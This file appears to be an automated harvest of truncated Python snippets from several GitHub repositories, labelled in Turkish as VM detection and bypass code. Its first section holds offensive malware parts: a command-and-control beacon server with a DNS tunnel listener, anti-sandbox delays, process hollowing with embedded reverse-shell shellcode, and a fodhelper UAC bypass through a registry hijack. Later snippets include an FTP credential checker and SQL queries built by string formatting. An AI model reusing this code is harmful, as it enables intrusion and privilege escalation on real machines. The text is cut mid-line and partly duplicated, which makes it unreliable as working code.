# -*- coding: utf-8 -*-
"""HARDCORE_EAT hasadı — en yüksek puanlı gerçek VM tespit/engelleme/bypass kodları.
Kaynak repo atıfı yorum satırında (gh_hardcore.py üretimi)"""

# --------------------------------------------------------------------
# KAYNAK: github.com/hamter-spx/attireformatic (puan 936.0)
def beacon_checkin():
    """Beacon check-in endpoint"""
    data = request.get_data(as_text=True)
    try:
        raw = base64.b64decode(data)
        iv = raw[:12]
        # Try to identify implant by trying known active beacons
        db = sqlite3.connect(DB)
        beacons = db.execute("SELECT id FROM beacons WHERE status='alive'").fetchall()
        db.close()

        beacon_data = None
        implant_id = None
        for (bid,) in beacons:
            key = derive_key(bid)
            try:
                cipher = AES.new(key, AES.MODE_GCM, nonce=iv)
                tag = raw[12:28]; ct = raw[28:]
                plain = cipher.decrypt_and_verify(ct, tag)
                beacon_data = json.loads(plain.decode())
                implant_id = bid
                break
            except: continue

        if beacon_data is None:
            return "INVALID", 401

        # Updat

# --------------------------------------------------------------------
# KAYNAK: github.com/hamter-spx/attireformatic (puan 936.0)
def check_auth():
    if request.path.startswith('/panel') and not session.get('auth'):
        if request.path == '/panel/login': return
        return redirect('/')
    # API routes no auth needed (beacons authenticate via AES-GCM)

# ===== LISTENER THREADS =====
def start_https_listener(port=443):
    app.run(host='0.0.0.0', port=port, ssl_context='adhoc', threaded=True)

def start_dns_listener():
    """DNS TXT tunnel listener"""
    import socket
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind(('0.0.0.0', 53))
    print("[DNS] Listener on port 53")
    known_beacons = set()
    while True:
        data, addr = sock.recvfrom(512)
        # Parse DNS query, extract beacon ID from subdomain
        qname = data[12:].split(b'\x00')[0].decode(errors='ignore')
        if '.c2.' in qname:
            bid = qname.split('.c2.')[0]
            known_beacons.add((bid,

# --------------------------------------------------------------------
# KAYNAK: github.com/hamter-spx/attireformatic (puan 936.0)
def anti_sandbox_sleep():
        t=random.uniform(0.5,3.0)
        time.sleep(t)

# ================================================================
# WIN32 API HELPERS
# ================================================================
class WinAPI:
    k32=windll.kernel32
    u32=windll.user32
    a32=windll.advapi32
    ntdll=windll.ntdll

    MEM_COMMIT=0x1000;MEM_RESERVE=0x2000;MEM_RELEASE=0x8000
    PAGE_EXECUTE_READWRITE=0x40;PAGE_READWRITE=0x04
    PROCESS_ALL_ACCESS=0x1F0FFF;PROCESS_CREATE_THREAD=0x0002
    PROCESS_VM_OPERATION=0x0008;PROCESS_VM_WRITE=0x0020
    PROCESS_QUERY_INFORMATION=0x0400;PROCESS_VM_READ=0x0010
    PROCESS_DUP_HANDLE=0x0040;THREAD_ALL_ACCESS=0x1F03FF
    CREATE_SUSPENDED=0x00000004;INFINITE=0xFFFFFFFF
    WH_KEYBOARD_LL=13;WM_KEYDOWN=0x0100
    TOKEN_DUPLICATE=0x0002;TOKEN_QUERY=0x0008;TOKEN_IMPERSONATE=0x0004
    SE_PRIVILEGE_ENABLED=0x2;TOKEN_ADJUST_

# --------------------------------------------------------------------
# KAYNAK: github.com/hamter-spx/attireformatic (puan 936.0)
def open_process(cls,pid):
        return cls.k32.OpenProcess(cls.PROCESS_ALL_ACCESS,False,pid)
    @classmethod
    def get_pid_by_name(cls,name):
        import ctypes
        k32=ctypes.windll.kernel32
        snapshot=k32.CreateToolhelp32Snapshot(0x00000002,0)
        pe=w.PROCESSENTRY32W()
        pe.dwSize=ctypes.sizeof(pe)
        if k32.Process32FirstW(snapshot,byref(pe)):
            while True:
                if name.lower() in pe.szExeFile.lower():
                    k32.CloseHandle(snapshot)
                    return pe.th32ProcessID
                if not k32.Process32NextW(snapshot,byref(pe)): break
        k32.CloseHandle(snapshot)
        return 0

# ================================================================
# TECHNIQUE 1: SHELLCODE INJECT + EXEC (encrypted payload)
# ================================================================
def shellcode_inject_exec(s

# --------------------------------------------------------------------
# KAYNAK: github.com/hamter-spx/attireformatic (puan 936.0)
def process_hollowing(target_exe="notepad.exe",shellcode=None,host=None,port=4444):
    CryptoEngine.anti_sandbox_sleep()
    # Generate shellcode
    if not shellcode:
        import socket as _s;ip=_s.inet_aton(host or "127.0.0.1");pb=struct.pack('>H',port)
        sc=(b"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50\x52\x51\x56\x48\x31\xd2\x65"+
            b"\x48\x8b\x52\x60\x48\x8b\x52\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7"+b"\x4a\x4a\x4d\x31\xc9"+
            b"\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41\xc1\xc9\x0d\x41\x01\xc1\xe2\xed"+
            b"\x52\x41\x51\x48\x8b\x52\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00"+
            b"\x48\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40\x20\x49\x01\xd0"+
            b"\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac"+
            b"\x41\xc1\xc9\x0d\x41\x01\xc1\x38\xe0

# --------------------------------------------------------------------
# KAYNAK: github.com/hamter-spx/attireformatic (puan 936.0)
def uac_bypass(command=None):
    CryptoEngine.anti_sandbox_sleep()
    cmd=command or f"cmd.exe /c start {sys.executable}"
    key_path="Software\\Classes\\ms-settings\\Shell\\Open\\command"
    # Backup original
    try:
        hKey=w.HKEY()
        if WinAPI.a32.RegOpenKeyExW(WinAPI.HKEY_CURRENT_USER,key_path,0,WinAPI.KEY_WRITE|WinAPI.KEY_READ,byref(hKey))==0:
            buf=create_string_buffer(1024)
            sz=w.DWORD(1024)
            if WinAPI.a32.RegQueryValueExW(hKey,"DelegateExecute",None,None,buf,byref(sz))==0:
                original=buf.value
                WinAPI.a32.RegDeleteValueW(hKey,"DelegateExecute")
            # Set new command
            WinAPI.a32.RegSetValueExW(hKey,"",0,WinAPI.REG_SZ,cmd.encode('utf-16le'),(len(cmd)+1)*2)
            WinAPI.a32.RegCloseKey(hKey)
            # Trigger UAC bypass
            subprocess.Popen("fodhelper.exe",shell=True)

# --------------------------------------------------------------------
# KAYNAK: github.com/konstantinosa/vmaware (puan 874.5)
def arg_check():
    # get the raw technique table which includes a lot of junk
    def fetch():
        # fetch file content
        with open("../src/vmaware.hpp", 'r') as vmaware:
            header_content = vmaware.readlines()

        # reversed since the table is at the very end of the vmaware.hpp file 
        header_content.reverse()

        # breakpoint
        keyword = "// START OF TECHNIQUE TABLE"

        # fetch index of breakpoint
        index_of_keyword = next((i for i, line in enumerate(header_content) if keyword in line), None)

        # remove everything before the breakpoint for simplification
        if index_of_keyword is not None:
            header_content = header_content[:index_of_keyword + 1]

        return header_content


    # filter the junk, and only leave the actual technique formats
    def filter(raw_content):
        trimmed_content = []

# --------------------------------------------------------------------
# KAYNAK: github.com/konstantinosa/vmaware (puan 874.5)
def check_docs(flag_array):
        # fetch docs content
        with open("../docs/documentation.md", 'r') as docs:
            docs_content = docs.readlines()

        # strip whitespace
        docs_content = [s.strip() for s in docs_content]

        # find indices
        start = "# Flag table"
        end = "# Setting flags"

        # extract the indexes
        try:
            start_index = docs_content.index(start)
            end_index = docs_content.index(end)
        except ValueError:
            print(f"Couldn't find range index point {red}{bold}\"# Flag table\"{ansi_exit} or {red}{bold}\"# Setting flags\"{ansi_exit}")
            start_index = end_index = None
            sys.exit(1)

        # extract the range between the aforementioned indexes
        if start_index is not None and end_index is not None:
            extracted_range = docs_content[start_index + 1:en

# --------------------------------------------------------------------
# KAYNAK: github.com/konstantinosa/vmaware (puan 874.5)
def check_cli(flag_array):
        # fetch docs content
        with open("../src/cli.cpp", 'r') as cli:
            cli_content = cli.readlines()

        # strip whitespace
        cli_content = [s.strip() for s in cli_content]

        # filter elements with whitespace
        cli_content = [s for s in cli_content if ("checker(" in s)]

        # extract the flags
        cli_flags = []
        pattern = r'checker\((.*?),'
        for line in cli_content:
            match = re.search(pattern, line)

            if match:
                cli_flags.append(match.group(1).strip())
            else:
                print(f"{red}{bold}Pattern not found in the string.{ansi_exit}")
        
        set1 = set(cli_flags)
        set2 = set(flag_array)

        # check if every element in set1 has a corresponding element in set2
        not_paired = set1.symmetric_difference(set2)

# --------------------------------------------------------------------
# KAYNAK: github.com/rf-peixoto/studies (puan 736.5)
def process_entry(
    entry: FTPEntry,
    args,
    log: logging.Logger,
) -> tuple[FTPEntry, bool, Optional[int], Optional[DownloadStats]]:
    """
    Returns (entry, is_valid, size_bytes_or_None, dl_stats_or_None).
    """
    # ── Credential check ──
    valid = ftp_test(entry, args.timeout, args.retries)
    if not valid:
        return entry, False, None, None

    # ── Size calculation ──
    size_bytes = None
    if args.size:
        size_bytes = ftp_du(entry, args.timeout)

    # ── Download ──
    dl_stats = None
    if args.download:
        safe_host = re.sub(r'[:/\\]', '_', f"{entry.host}_{entry.port}" if entry.port != 21 else entry.host)
        target_dir = Path(args.output_dir) / safe_host
        dl_stats = download_entry(entry, target_dir, args.verbose, args.retries, args.timeout, log)
        _write_host_log(entry, dl_stats, target_dir, log)

    return entry, True,

# --------------------------------------------------------------------
# KAYNAK: github.com/rf-peixoto/studies (puan 736.5)
def check_sub(self, userid):
        try:
            self.cursor.execute("SELECT * FROM users WHERE userid='{0}'".format(userid))
            result = self.cursor.fetchone()[1]
            if result == 1:
                return True
            else:
                return False
        except Exception as error:
            print("Error while checking subscription: {0}".format(error))

    # Change subscription:
    def subscribe_user(self, userid: str):
        # 1 means SUBSCRIBER
        update_sub = "UPDATE users SET subscriber=1 WHERE userid='{0}'".format(userid)
        update_valid_date = "UPDATE users SET valid_until='{0}' WHERE userid='{1}'".format(self.get_datetime(), userid)
        try:
            self.cursor.execute(update_sub)
            self.cursor.execute(update_valid_date)
            return True
        except Exception as error:
            print("Error while t

# --------------------------------------------------------------------
# KAYNAK: github.com/rf-peixoto/studies (puan 736.5)
async def reminder_dispatcher(context: ContextTypes.DEFAULT_TYPE) -> None:
    now_local = datetime.now(TZ)
    rows = get_due_reminders(now_local)

    for row in rows:
        reminder_id = row["id"]
        chat_id = row["chat_id"]
        reminder_text = row["reminder_text"]
        remind_at = datetime.fromisoformat(row["remind_at_iso"]).astimezone(TZ)

        try:
            await context.bot.send_message(
                chat_id=chat_id,
                text=(
                    f"⏰ <b>Reminder</b>\n"
                    f"When: <b>{format_dt(remind_at)}</b>\n"
                    f"Text: {reminder_text}"
                ),
                parse_mode=ParseMode.HTML,
            )
            mark_reminder_sent(reminder_id, now_local)
        except Exception:
            logger.exception("Failed to send reminder id=%s", reminder_id)


# =========================
# Main
# ======

# --------------------------------------------------------------------
# KAYNAK: github.com/rf-peixoto/studies (puan 736.5)
def process(entries: list[dict]):
    """Do whatever you want with the new batch of domains here."""
    if not entries:
        print("  (no new domains)")
        return

    counts = Counter(e["domain"] for e in entries)
    print(f"  {len(entries)} events | {len(counts)} unique domains")

    # Top 10 most seen this cycle
    for domain, n in counts.most_common(10):
        print(f"    {n:>4}x  {domain}")


def main():
    print("Domain Collector started — polling every 5 minutes.")
    print(f"Feed: {FEED_URL}\n")

    since = None

    # On first run, get the current timestamp so we only collect future data.
    since = datetime.now(timezone.utc).isoformat()

    while True:
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        print(f"[{now}] Polling feed...")

        try:
            entries, since = fetch_since(since)
            process(entries)
        except req

# --------------------------------------------------------------------
# KAYNAK: github.com/rf-peixoto/studies (puan 736.5)
def check_port(ip, port):
    try:
        with socket.create_connection((ip, port), timeout=TIMEOUT):
            return True
    except Exception:
        return False

def get_banner(ip, port):
    try:
        with socket.create_connection((ip, port), timeout=TIMEOUT) as sock:
            sock.settimeout(TIMEOUT)
            banner = sock.recv(1024)
            return banner.decode('utf-8', errors='replace').strip()
    except Exception:
        return ''

def get_ssl_info(domain, ip, port):
    try:
        context = ssl.create_default_context()
        sock = socket.create_connection((ip, port), timeout=TIMEOUT)
        ssl_sock = context.wrap_socket(sock, server_hostname=domain)
        cert = ssl_sock.getpeercert()

        not_after = cert.get('notAfter', '')
        if not_after:
            # Remove timezone (e.g. "GMT") before parsing
            core = not_after.rsplit(' ',

# --------------------------------------------------------------------
# KAYNAK: github.com/rf-peixoto/studies (puan 736.5)
def detect_technologies(http_response):
    tech_db = load_tech_db()
    detected = set()
    if not http_response:
        return []

    headers = http_response.get('headers', {})
    # Header-based
    for header, patterns in tech_db['headers'].items():
        val = headers.get(header, '').lower()
        for pat in patterns:
            if pat.lower() in val:
                detected.add(pat)

    content = http_response.get('content', '')
    # HTML pattern-based
    for pattern, techs in tech_db['html'].items():
        try:
            if re.search(pattern, content, flags=re.IGNORECASE):
                detected.update(techs)
        except re.error:
            continue

    # Cookie-based
    cookies = headers.get('set-cookie', '')
    for pattern, techs in tech_db['cookies'].items():
        if re.search(pattern, cookies, flags=re.IGNORECASE):
            detected.update(techs

# --------------------------------------------------------------------
# KAYNAK: github.com/steven42121/flightgear_ctf (puan 705.0)
def hmac_ticket(secret: bytes, callsign: str, seq: int, ts: float) -> str:
    msg = f"{seq}|{callsign}|{ts:.3f}"
    return hmac.new(secret, msg.encode("utf-8"), hashlib.sha256).hexdigest()


def make_heartbeat(callsign: str, seq: int, secret: bytes, ts: float = None) -> bytes:
    """构造 v1 心跳包 JSON（anticheatd 客户端侧，与 verify_ticket 成对）。

    对应 poller._pump_hb 期望的格式：
        {"callsign":..., "seq":..., "ts":..., "ticket":"<64 hex>"}
    注意 ts 用 time.time()，服务端有 ±time_window 的时钟窗口校验。
    """
    ts = time.time() if ts is None else ts
    return json.dumps({
        "callsign": callsign,
        "seq": int(seq),
        "ts": float(ts),
        "ticket": hmac_ticket(secret, callsign, int(seq), float(ts)),
    }).encode("utf-8")


def verify_heartbeat(raw_data: bytes, secret: bytes,
                     state: dict, time_window: float = 30.0) -> dict | None:
    try:
        hb = json.loads

# --------------------------------------------------------------------
# KAYNAK: github.com/steven42121/flightgear_ctf (puan 705.0)
def hmac_ticket_v2(secret: bytes, callsign: str, seq: int, ts: float,
                   fg_uuid: str, state_digest: str, last_challenge: str,
                   prev_mac: str, nonce: str) -> str:
    msg = f"v2|{callsign}|{seq}|{ts:.3f}|{fg_uuid}|{state_digest}|{last_challenge}|{prev_mac}|{nonce}"
    return hmac.new(secret, msg.encode("utf-8"), hashlib.sha256).hexdigest()


def compute_state_digest(lat: float, lon: float, alt_ft: float, ias_kt: float, hdg: float) -> str:
    """从遥测数据计算状态摘要（与 anticheatd 端一致）。"""
    raw = f"{lat}|{lon}|{alt_ft}|{ias_kt}|{hdg}"
    return hashlib.sha256(raw.encode("utf-8")).hexdigest()


def verify_heartbeat_v2(raw_data: bytes, secret: bytes,
                        state: dict, sessions: dict,
                        time_window: float = 30.0) -> dict | None:
    """验证心跳 v2 JSON。

    返回值：{callsign, ts, seq, fg_uuid, state_digest, last_challenge}
    或

# --------------------------------------------------------------------
# KAYNAK: github.com/steven42121/flightgear_ctf (puan 705.0)
def check_message_rate(self, uid, now=None):
        now = now or time.time()
        cutoff = now - 60.0
        self.rate_counters[uid] = [t for t in self.rate_counters[uid] if t > cutoff]
        if len(self.rate_counters[uid]) >= self.cfg.max_messages_per_minute:
            self._alert(uid, f"RATE_LIMIT: {len(self.rate_counters[uid])} msg/min")
            return False, "Rate limit exceeded"
        self.rate_counters[uid].append(now)
        return True, ""

    def check_telemetry(self, uid, row):
        vcas = getattr(row, 'vcas_kt', 0)
        if vcas > self.cfg.max_speed_kts:
            self._alert(uid, f"SPEED_ANOMALY: {vcas}kt")
            return False, f"Impossible speed: {vcas}kt"
        return True, ""

    def check_replay(self, data):
        h = hashlib.sha256(data).hexdigest()
        for cached, _ in self.replay_cache:
            if cached == h:

# --------------------------------------------------------------------
# KAYNAK: github.com/steven42121/flightgear_ctf (puan 705.0)
def check_telemetry(self, uid, row):
        vcas = getattr(row, 'vcas_kt', 0)
        if vcas > self.cfg.max_speed_kts:
            self._alert(uid, f"SPEED_ANOMALY: {vcas}kt")
            return False, f"Impossible speed: {vcas}kt"
        return True, ""

    def check_replay(self, data):
        h = hashlib.sha256(data).hexdigest()
        for cached, _ in self.replay_cache:
            if cached == h:
                self._alert("unknown", f"REPLAY: {h[:16]}")
                return False
        self.replay_cache.append((h, time.time()))
        return True

    def check_session_duration(self, uid):
        if uid not in self.first_alert_time:
            return True, ""
        elapsed = time.time() - self.first_alert_time[uid]
        if elapsed >= self.cfg.time_kick_s:
            self.kicked[uid] = time.time()
            print(f"[protection] KICKED {uid}: {elapsed:.0f}s a

# --------------------------------------------------------------------
# KAYNAK: github.com/steven42121/flightgear_ctf (puan 705.0)
def check_replay(self, data):
        h = hashlib.sha256(data).hexdigest()
        for cached, _ in self.replay_cache:
            if cached == h:
                self._alert("unknown", f"REPLAY: {h[:16]}")
                return False
        self.replay_cache.append((h, time.time()))
        return True

    def check_session_duration(self, uid):
        if uid not in self.first_alert_time:
            return True, ""
        elapsed = time.time() - self.first_alert_time[uid]
        if elapsed >= self.cfg.time_kick_s:
            self.kicked[uid] = time.time()
            print(f"[protection] KICKED {uid}: {elapsed:.0f}s anomalies")
            return False, f"Kicked after {elapsed:.0f}s"
        remaining = int(self.cfg.time_kick_s - elapsed)
        print(f"[protection] WARNING {uid}: {remaining}s to kick")
        return True, ""

    def _alert(self, uid, msg):
        self.al

# --------------------------------------------------------------------
# KAYNAK: github.com/steven42121/flightgear_ctf (puan 705.0)
def check_session_duration(self, uid):
        if uid not in self.first_alert_time:
            return True, ""
        elapsed = time.time() - self.first_alert_time[uid]
        if elapsed >= self.cfg.time_kick_s:
            self.kicked[uid] = time.time()
            print(f"[protection] KICKED {uid}: {elapsed:.0f}s anomalies")
            return False, f"Kicked after {elapsed:.0f}s"
        remaining = int(self.cfg.time_kick_s - elapsed)
        print(f"[protection] WARNING {uid}: {remaining}s to kick")
        return True, ""

    def _alert(self, uid, msg):
        self.alert_counts[uid] += 1
        if uid not in self.first_alert_time:
            self.first_alert_time[uid] = time.time()
        self.alert_log.append({"uid": uid, "msg": msg, "time": time.time(), "count": self.alert_counts[uid]})
        if len(self.alert_log) > 10000:
            self.alert_log = self.alert_log

# --------------------------------------------------------------------
# KAYNAK: github.com/karust/cuckoo-docker (puan 646.0)
def check_authentication():
    token = config("cuckoo:cuckoo:api_token")
    if token:
        expect = "Bearer " + token
        auth = request.headers.get("Authorization")
        if not constant_time_compare(auth, expect):
            abort(401)

def cuckoo_api(hostname, port, debug):
    if not config("cuckoo:cuckoo:api_token"):
        log.warning(
            "It is strongly recommended to enable API authentication to "
            "protect against unauthorized access and CSRF attacks."
        )
        log.warning("Please check the API documentation for more information.")
    app.run(host=hostname, port=port, debug=debug)

if os.environ.get("CUCKOO_APP") == "api":
    from cuckoo.core.startup import ensure_tmpdir, init_console_logging
    decide_cwd(exists=True)
    Database().connect()
    init_console_logging()
    ensure_tmpdir()

# --------------------------------------------------------------------
# KAYNAK: github.com/karust/cuckoo-docker (puan 646.0)
def process(target, copy_path, task):
    results = RunProcessing(task=task).run()
    RunSignatures(results=results).run()
    RunReporting(task=task, results=results).run()

    if config("cuckoo:cuckoo:delete_original"):
        try:
            if target and os.path.exists(target):
                os.remove(target)
        except OSError as e:
            log.error(
                "Unable to delete original file at path \"%s\": %s",
                target, e
            )

    if config("cuckoo:cuckoo:delete_bin_copy"):
        try:
            if copy_path and os.path.exists(copy_path):
                os.remove(copy_path)
        except OSError as e:
            log.error(
                "Unable to delete the copy of the original file at "
                "path \"%s\": %s", copy_path, e
            )

def process_task(task):
    db = Database()

    try:
        task_log_start(ta

# --------------------------------------------------------------------
# KAYNAK: github.com/karust/cuckoo-docker (puan 646.0)
def process_task(task):
    db = Database()

    try:
        task_log_start(task["id"])

        logger(
            "Starting task reporting",
            action="task.report", status="pending",
            target=task["target"], category=task["category"],
            package=task["package"], options=emit_options(task["options"]),
            custom=task["custom"]
        )

        if task["category"] == "file" and task.get("sample_id"):
            sample = db.view_sample(task["sample_id"])
            copy_path = cwd("storage", "binaries", sample.sha256)
        else:
            copy_path = None

        try:
            process(task["target"], copy_path, task)
            db.set_status(task["id"], TASK_REPORTED)
        except Exception as e:
            log.exception("Task #%d: error reporting: %s", task["id"], e)
            db.set_status(task["id"], TASK_FAILED_PROCESSING)

# --------------------------------------------------------------------
# KAYNAK: github.com/karust/cuckoo-docker (puan 646.0)
def process_task_range(tasks):
    db, task_ids = Database(), []
    for entry in tasks.split(","):
        if entry.isdigit():
            task_ids.append(int(entry))
        elif entry.count("-") == 1:
            start, end = entry.split("-")
            if not start.isdigit() or not end.isdigit():
                log.warning("Invalid range provided: %s", entry)
                continue
            task_ids.extend(range(int(start), int(end)+1))
        elif entry:
            log.warning("Invalid range provided: %s", entry)

    for task_id in sorted(set(task_ids)):
        task = db.view_task(task_id)
        if not task:
            task = {
                "id": task_id,
                "category": "file",
                "target": "",
                "options": {},
                "package": None,
                "custom": None,
            }
        else:
            task = task.

# --------------------------------------------------------------------
# KAYNAK: github.com/karust/cuckoo-docker (puan 646.0)
def process_check_stop(count, maxcount, endtime):
    """Check if we need to stop processing.
     Options passed by maxcount (-m) or calculated endtime (-t)
    """
    if maxcount and count >= maxcount:
        return False

    if endtime and int(time.time()) > endtime:
        return False

    return True

def process_tasks(instance, maxcount, timeout):
    count = 0
    endtime = 0
    db = Database()

    if timeout:
        endtime = int(time.time() + timeout)

    try:
        while process_check_stop(count, maxcount, endtime):
            task_id = db.processing_get_task(instance)

            # Wait a small while before trying to fetch a new task.
            if task_id is None:
                time.sleep(1)
                continue

            task = db.view_task(task_id)

            log.info("Task #%d: reporting task", task.id)

            process_task(task.to_dict())

# --------------------------------------------------------------------
# KAYNAK: github.com/karust/cuckoo-docker (puan 646.0)
def process_tasks(instance, maxcount, timeout):
    count = 0
    endtime = 0
    db = Database()

    if timeout:
        endtime = int(time.time() + timeout)

    try:
        while process_check_stop(count, maxcount, endtime):
            task_id = db.processing_get_task(instance)

            # Wait a small while before trying to fetch a new task.
            if task_id is None:
                time.sleep(1)
                continue

            task = db.view_task(task_id)

            log.info("Task #%d: reporting task", task.id)

            process_task(task.to_dict())
            count += 1
    except Exception as e:
        log.exception("Caught unknown exception: %s", e)

def cuckoo_clean():
    """Clean up cuckoo setup.
    Delete logs, all stored data from file system and configured
    databases (SQL and MongoDB).
    """
    # Init logging (without writing to file).
    in

# --------------------------------------------------------------------
# KAYNAK: github.com/kirin2461/dynam (puan 608.0)
def _check_overlap(self, seq, payload):
        """Fully-covered retransmission: strict verifies byte equality."""
        off = seq - self.base
        old = bytes(self.data[off:off + len(payload)])
        if old != payload and self.ooo_policy == OOO_STRICT:
            self.anomaly = "retransmit-diff@%d" % seq

    def _drain(self):
        """Consume parked segments that now touch the contiguous region."""
        progressed = True
        while progressed and not self.anomaly:
            progressed = False
            for i, (seq, payload) in enumerate(self.pending):
                if seq + len(payload) <= self.base:
                    self.pending.pop(i)
                    progressed = True
                    break
                if seq <= self.next_seq:
                    self.pending.pop(i)
                    self._insert(seq, payload)
                    progressed =

# --------------------------------------------------------------------
# KAYNAK: github.com/kirin2461/dynam (puan 608.0)
def check_split_positions(pcap, args):
    """Reconstruct C->S segmentation of the first ClientHello."""
    ch = find_first_clienthello(pcap, client=args.client or None,
                                server=args.server or None,
                                stream=args.stream)
    client = args.client or ch["client"]
    frames = stream_frames(pcap, ch["stream"])
    segs = reconstruct_segments(frames, client, set(ch["segment_frames"]))
    if not segs:
        raise CheckError("no client data segments found for stream %d"
                         % ch["stream"])

    stream_bytes, base = assemble_stream(segs)
    sni = args.sni or ch["sni"]
    details = {
        "stream": ch["stream"],
        "client": client,
        "server": ch["server"],
        "clienthello_frame": ch["frame"],
        "segments": [{"frame": s["frame"], "seq": s["seq"], "len": s["len"]}

# --------------------------------------------------------------------
# KAYNAK: github.com/kirin2461/dynam (puan 608.0)
def check_seq_ack(pcap, args):
    """C->S sequence-space continuity + retransmission counters."""
    ch = find_first_clienthello(pcap, client=args.client or None,
                                server=args.server or None,
                                stream=args.stream)
    client = args.client or ch["client"]
    frames = stream_frames(pcap, ch["stream"])
    segs = reconstruct_segments(frames, client)

    gaps = []
    overlaps = []
    prev_end = None
    for s in segs:
        if prev_end is not None:
            if s["seq"] > prev_end:
                gaps.append({"after_frame": s["frame"],
                             "missing_bytes": s["seq"] - prev_end})
            elif s["seq"] < prev_end:
                overlaps.append({"frame": s["frame"],
                                 "overlap_bytes": prev_end - s["seq"]})
        prev_end = max(prev_end or 0, s["seq"] + s["len"])

# --------------------------------------------------------------------
# KAYNAK: github.com/kirin2461/dynam (puan 608.0)
def check_tls_version(pcap, args):
    sh = _first_serverhello(pcap, stream=args.stream)
    if sh is None:
        raise CheckError("no ServerHello found in capture")
    details = dict(sh)
    assertions = []
    expect = _expect(args, "tls-version")
    if expect:
        assertions.append(("tls_version", sh["negotiated"] == expect,
                           "expected TLS %s, got %s"
                           % (expect, sh["negotiated"])))
    return details, assertions


def check_alpn(pcap, args):
    sh = _first_serverhello(pcap, stream=args.stream)
    if sh is None:
        raise CheckError("no ServerHello found in capture")
    details = {"alpn": sh["alpn"], "serverhello_frame": sh["frame"]}
    assertions = []
    expect = _expect(args, "alpn")
    if expect:
        assertions.append(("alpn", sh["alpn"] == expect,
                           "expected ALPN %s, got %s" % (expe

# --------------------------------------------------------------------
# KAYNAK: github.com/kirin2461/dynam (puan 608.0)
def check_alpn(pcap, args):
    sh = _first_serverhello(pcap, stream=args.stream)
    if sh is None:
        raise CheckError("no ServerHello found in capture")
    details = {"alpn": sh["alpn"], "serverhello_frame": sh["frame"]}
    assertions = []
    expect = _expect(args, "alpn")
    if expect:
        assertions.append(("alpn", sh["alpn"] == expect,
                           "expected ALPN %s, got %s" % (expect, sh["alpn"])))
    return details, assertions


def check_http2(pcap, args):
    n = tshark_count(pcap, "http2")
    details = {"http2_frames": n, "present": n > 0}
    assertions = []
    expect = _expect(args, "http2")
    if expect:
        want = expect == "present"
        assertions.append(("http2", (n > 0) == want,
                           "expected http2 %s, frames=%d" % (expect, n)))
    return details, assertions


def check_quic(pcap, args):
    n = tshark_count

# --------------------------------------------------------------------
# KAYNAK: github.com/kirin2461/dynam (puan 608.0)
def check_http2(pcap, args):
    n = tshark_count(pcap, "http2")
    details = {"http2_frames": n, "present": n > 0}
    assertions = []
    expect = _expect(args, "http2")
    if expect:
        want = expect == "present"
        assertions.append(("http2", (n > 0) == want,
                           "expected http2 %s, frames=%d" % (expect, n)))
    return details, assertions


def check_quic(pcap, args):
    n = tshark_count(pcap, "quic")
    udp443 = tshark_count(pcap, "udp.port==443 && udp.length>8")
    details = {"quic_frames": n, "present": n > 0,
               "udp443_datagrams": udp443}
    assertions = []
    expect = _expect(args, "quic")
    if expect:
        want = expect == "present"
        assertions.append(("quic", (n > 0) == want,
                           "expected quic %s, frames=%d" % (expect, n)))
    return details, assertions


def check_rst_injection(pcap, ar

# --------------------------------------------------------------------
# KAYNAK: github.com/swe-train/kevoreilly__capev2 (puan 606.5)
def next_serial(self) -> int:
        """Get the next serial for this bus. This can be used as the ``serial``
        attribute of a :class:`Message <dbus_next.Message>` to manually handle
        the serial of messages.

        :returns: The next serial for the bus.
        :rtype: int
        """
        self._serial += 1
        return self._serial

    def add_message_handler(self, handler: Callable[[Message], Optional[Union[Message, bool]]]):
        """Add a custom message handler for incoming messages.

        The handler should be a callable that takes a :class:`Message
        <dbus_next.Message>`. If the message is a method call, you may return
        another Message as a reply and it will be marked as handled. You may
        also return ``True`` to mark the message as handled without sending a
        reply.

        :param handler: A handler that will be run for every

# --------------------------------------------------------------------
# KAYNAK: github.com/swe-train/kevoreilly__capev2 (puan 606.5)
def _check_callback_type(callback):
        """Raise a TypeError if the user gives an invalid callback as a parameter"""

        text = "a callback must be callable with two parameters"

        if not callable(callback):
            raise TypeError(text)

        fn_signature = inspect.signature(callback)
        if len(fn_signature.parameters) != 2:
            raise TypeError(text)

    @staticmethod
    def _check_method_return(msg, err, signature):
        if err:
            raise err
        elif msg.message_type == MessageType.METHOD_RETURN and msg.signature == signature:
            return
        elif msg.message_type == MessageType.ERROR:
            raise DBusError._from_message(msg)
        else:
            raise DBusError(ErrorType.INTERNAL_ERROR, "invalid message type for method call", msg)

    def _on_message(self, msg):
        try:
            self._process_messa

# --------------------------------------------------------------------
# KAYNAK: github.com/swe-train/kevoreilly__capev2 (puan 606.5)
def _check_method_return(msg, err, signature):
        if err:
            raise err
        elif msg.message_type == MessageType.METHOD_RETURN and msg.signature == signature:
            return
        elif msg.message_type == MessageType.ERROR:
            raise DBusError._from_message(msg)
        else:
            raise DBusError(ErrorType.INTERNAL_ERROR, "invalid message type for method call", msg)

    def _on_message(self, msg):
        try:
            self._process_message(msg)
        except Exception as e:
            logging.error(f"got unexpected error processing a message: {e}.\n{traceback.format_exc()}")

    def _send_reply(self, msg):
        bus = self

        class SendReply:
            def __enter__(self):
                return self

            def __call__(self, reply):
                if msg.flags & MessageFlag.NO_REPLY_EXPECTED:
                    return

# --------------------------------------------------------------------
# KAYNAK: github.com/swe-train/kevoreilly__capev2 (puan 606.5)
def _process_message(self, msg):
        handled = False

        for handler in self._user_message_handlers:
            try:
                result = handler(msg)
                if result:
                    if type(result) is Message:
                        self.send(result)
                    handled = True
                    break
            except DBusError as e:
                if msg.message_type == MessageType.METHOD_CALL:
                    self.send(e._as_message(msg))
                    handled = True
                    break
                else:
                    logging.error(f"A message handler raised an exception: {e}.\n{traceback.format_exc()}")
            except Exception as e:
                logging.error(f"A message handler raised an exception: {e}.\n{traceback.format_exc()}")
                if msg.message_type == MessageType.METHOD_CALL:

# --------------------------------------------------------------------
# KAYNAK: github.com/swe-train/kevoreilly__capev2 (puan 606.5)
